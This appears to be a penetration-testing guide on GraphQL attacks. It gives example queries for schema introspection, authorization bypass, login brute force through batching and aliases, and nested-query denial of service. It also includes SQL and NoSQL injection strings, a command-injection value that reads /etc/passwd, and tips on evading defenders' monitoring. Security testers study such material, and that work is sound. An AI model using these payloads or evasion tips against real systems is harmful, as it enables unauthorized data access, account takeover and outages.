# GraphQL Attack Techniques

> **OWASP Mapping:** WSTG-INPV-01 — Testing for Input Validation
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-285
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

GraphQL has become a dominant API paradigm for modern applications, offering clients the flexibility to request exactly the data they need. However, this flexibility creates a substantially different attack surface compared to REST APIs. The introspection system, query language, and resolver architecture introduce vulnerabilities that many development teams fail to anticipate.

From a penetration tester's perspective, GraphQL is often more permissive than REST by default. Introspection can reveal the entire schema, batch queries enable brute force attacks that bypass rate limiting, and the single-endpoint nature means traditional path-based WAF rules are ineffective. Authorization is typically implemented at the resolver level rather than at the endpoint level, creating inconsistent enforcement across the schema.

## Technical Deep-Dive

### GraphQL Fundamentals for Pentesters

GraphQL operates over a single endpoint (typically `/graphql` or `/api/graphql`) using POST requests with a JSON body containing the query.

**Core operations:**
```graphql
# Query — read data
query {
  user(id: 1001) {
    name
    email
    role
  }
}

# Mutation — modify data
mutation {
  updateUser(id: 1001, input: {role: "admin"}) {
    id
    role
  }
}

# Subscription — real-time data (WebSocket-based)
subscription {
  newMessage(channelId: "general") {
    content
    author
  }
}
```

**Common GraphQL endpoint locations:**
```
/graphql
/api/graphql
/graphql/v1
/api/v1/graphql
/graphql/console
/graphiql
/playground
/altair
/explorer
```

### Introspection Query Exploitation

Introspection is GraphQL's self-documenting feature that reveals the entire schema, including types, fields, queries, mutations, and their arguments.

**Full introspection query:**
```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      name
      type { ...TypeRef }
      defaultValue
    }
    type { ...TypeRef }
    isDeprecated
    deprecationReason
  }
  inputFields {
    name
    type { ...TypeRef }
    defaultValue
  }
  enumValues(includeDeprecated: true) {
    name
    description
  }
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
    }
  }
}
```

**Quick schema enumeration:**
```graphql
# List all types
{ __schema { types { name kind description } } }

# Get fields for a specific type
{ __type(name: "User") { fields { name type { name kind } } } }

# List all queries
{ __schema { queryType { fields { name args { name type { name } } } } } }

# List all mutations
{ __schema { mutationType { fields { name args { name type { name } } } } } }
```

Introspection data reveals the complete API surface, including internal types, deprecated fields with sensitive data, and administrative mutations.

### Enumeration When Introspection Is Disabled

When introspection is blocked, alternative techniques can reconstruct the schema.

**Field suggestion exploitation:**
Many GraphQL implementations return suggestions when a field name is close to a valid one:
```graphql
# Send intentionally misspelled field
{ user { naem } }

# Server response:
# "Did you mean 'name'?"
```

Automate this by sending common field names with slight modifications and parsing suggestion responses.

**Error-based enumeration:**
```graphql
# Invalid field returns error with valid field hints
{ user { nonexistent_field } }
# Error: "Cannot query field 'nonexistent_field' on type 'User'.
#  Did you mean 'name', 'email', 'role'?"
```

**Clairvoyance tool:**
```bash
# Automated schema reconstruction without introspection
python3 clairvoyance.py -u https://target.com/graphql -w wordlist.txt -o schema.json
```

**Wordlist-based brute force:**
```graphql
# Try common query names
{ users { id } }
{ user(id: 1) { id } }
{ me { id } }
{ currentUser { id } }
{ allUsers { id } }
{ accounts { id } }
{ admin { id } }
{ settings { id } }
```

### Authorization Bypass

GraphQL authorization is typically enforced at the resolver level, and inconsistencies are common.

**Field-level access control testing:**
```graphql
# Normal user query
query {
  user(id: 1001) {
    name
    email
  }
}

# Add sensitive fields the UI doesn't request
query {
  user(id: 1001) {
    name
    email
    ssn
    passwordHash
    internalNotes
    salary
    role
    permissions
  }
}
```

**Cross-object authorization:**
```graphql
# Access another user's data through relationship traversal
query {
  user(id: 1001) {
    name
    orders {
      id
      items {
        product {
          seller {
            bankAccount    # Traversing relationships to reach sensitive data
          }
        }
      }
    }
  }
}
```

**Mutation authorization bypass:**
```graphql
# Test if mutations enforce authorization
mutation {
  deleteUser(id: 1002) {
    success
  }
}

mutation {
  updateUserRole(userId: 1001, role: ADMIN) {
    id
    role
  }
}

mutation {
  createApiKey(userId: 1001, permissions: ["ADMIN"]) {
    key
  }
}
```

### Batching Attacks

GraphQL allows multiple queries in a single HTTP request, enabling brute force attacks that bypass per-request rate limiting.

**Array-based batching:**
```json
[
  {"query": "mutation { login(user: \"admin\", pass: \"password1\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"password2\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"password3\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"password4\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"password5\") { token } }"}
]
```

**Alias-based batching (single query, multiple operations):**
```graphql
query {
  attempt1: login(user: "admin", pass: "password1") { token }
  attempt2: login(user: "admin", pass: "password2") { token }
  attempt3: login(user: "admin", pass: "password3") { token }
  attempt4: login(user: "admin", pass: "password4") { token }
  attempt5: login(user: "admin", pass: "password5") { token }
}
```

This sends a single HTTP request containing hundreds of login attempts, bypassing request-based rate limits and WAF rules.

### Nested Query Denial of Service

Circular relationships in the schema enable resource exhaustion attacks.

```graphql
# If User has posts and Post has author (circular)
query {
  user(id: 1) {
    posts {
      author {
        posts {
          author {
            posts {
              author {
                # Nesting continues...
                posts { title }
              }
            }
          }
        }
      }
    }
  }
}
```

**Testing for query depth limits:**
- Start with shallow queries and progressively increase nesting
- Monitor response times for exponential slowdowns
- Check for query complexity or depth error messages
- Fragment-based nesting can sometimes bypass simple depth checks:

```graphql
fragment Recurse on User {
  posts {
    author {
      ...Recurse
    }
  }
}
query { user(id: 1) { ...Recurse } }
```

### Injection via GraphQL Arguments

GraphQL does not inherently sanitize input — it passes arguments to resolvers which interact with backends.

**SQL Injection through resolvers:**
```graphql
query {
  user(name: "admin' OR '1'='1") {
    id
    email
  }
}

query {
  searchProducts(query: "test' UNION SELECT username,password FROM users--") {
    name
    price
  }
}
```

**NoSQL Injection:**
```graphql
query {
  user(filter: "{\"$gt\": \"\"}") {
    id
    name
  }
}
```

**Command Injection (rare but possible in resolvers that execute system commands):**
```graphql
mutation {
  generateReport(format: "pdf; cat /etc/passwd") {
    url
  }
}
```

### Alias-Based Rate Limit Bypass

```graphql
# Each alias counts as a separate field resolution but one HTTP request
query {
  q1: user(id: 1) { email }
  q2: user(id: 2) { email }
  q3: user(id: 3) { email }
  # ... enumerate thousands of users in one request
  q1000: user(id: 1000) { email }
}
```

This technique is particularly effective for:
- User enumeration
- Data scraping
- OTP/token brute forcing
- IDOR exploitation at scale

### GraphQL-Specific IDOR

```graphql
# Direct object access
query { order(id: "ORDER-1001") { total items { name } shippingAddress } }
query { order(id: "ORDER-1002") { total items { name } shippingAddress } }

# Through nested queries — access objects via relationships
query {
  organization(id: 1) {
    members {
      id
      privateDocuments {    # May not check if requesting user is the member
        content
      }
    }
  }
}
```

### Burp Suite Integration

**InQL Extension:**
- Install from BApp Store
- Automatically sends introspection queries and parses the schema
- Generates query templates for all discovered queries and mutations
- Visualizes the schema as a navigable tree
- Integrates with Repeater for manual testing

**Testing workflow in Burp:**
1. Proxy traffic and identify GraphQL endpoints in HTTP History
2. Send introspection query via Repeater
3. Use InQL to parse the schema and generate templates
4. Test each query/mutation for authorization issues
5. Use Intruder with alias-based batching for enumeration

## Detection & Mitigation Awareness

**What defenders monitor:**
- Introspection queries in production
- Queries exceeding depth or complexity thresholds
- Batch queries with high operation counts
- Error messages revealing schema information
- Queries requesting fields not used by the legitimate frontend

**Evasion considerations:**
- Avoid sending full introspection queries — use targeted `__type` queries instead
- Spread alias-based enumeration across multiple requests
- Use fragments to obscure query structure
- Match query patterns observed from the legitimate application
- Avoid triggering query complexity limits by staying just below thresholds

**Common GraphQL security controls:**
- Introspection disabled in production
- Query depth limiting (typically 5-10 levels)
- Query complexity analysis and cost limiting
- Persisted queries (only pre-approved queries accepted)
- Field-level authorization in resolvers
- Rate limiting per operation, not just per request

## Cross-References

- [API Schema Discovery](../03-mapping-and-analysis/api-schema-discovery.md) — Finding GraphQL endpoints and documentation
- [SQL Injection](../06-injection-attacks/sql-injection.md) — Injection through GraphQL resolvers
- [REST API Testing](rest-api-testing.md) — Complementary REST API attack techniques
- [WebSocket Testing](websocket-testing.md) — GraphQL subscriptions use WebSockets
- [API Fuzzing Methodology](../../16-fuzzing-methodology/api-fuzzing.md) -- API fuzzing methodology for GraphQL and REST endpoints

## References

- OWASP GraphQL Cheat Sheet
- GraphQL Security Best Practices (graphql.org)
- InQL — GraphQL Security Testing (github.com/doyensec/inql)
- graphql-cop — GraphQL Security Auditor (github.com/dolevf/graphql-cop)
- Clairvoyance — Schema reconstruction (github.com/nikitastupin/clairvoyance)
- graphql-voyager — Schema visualization (github.com/graphql-kit/graphql-voyager)
- "Black Hat GraphQL" by Nick Aleks and Dolev Farhi (No Starch Press)
